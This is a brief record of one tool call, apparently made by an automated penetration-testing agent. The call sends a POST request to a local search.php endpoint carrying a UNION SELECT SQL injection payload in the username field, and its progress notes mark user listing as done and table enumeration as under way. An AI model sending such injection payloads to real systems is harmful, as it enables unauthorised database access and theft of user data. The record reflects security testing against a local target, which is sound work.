# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test UNION SELECT with 1 column","directly_call_identifier":"sqli_union_select_1_column","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/UNION/**/SELECT/**/1--/**/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"next_movements":[{"id":"sqli_list_all_users","op":"done"},{"id":"sqli_union_tables","op":"doing"}]}
```

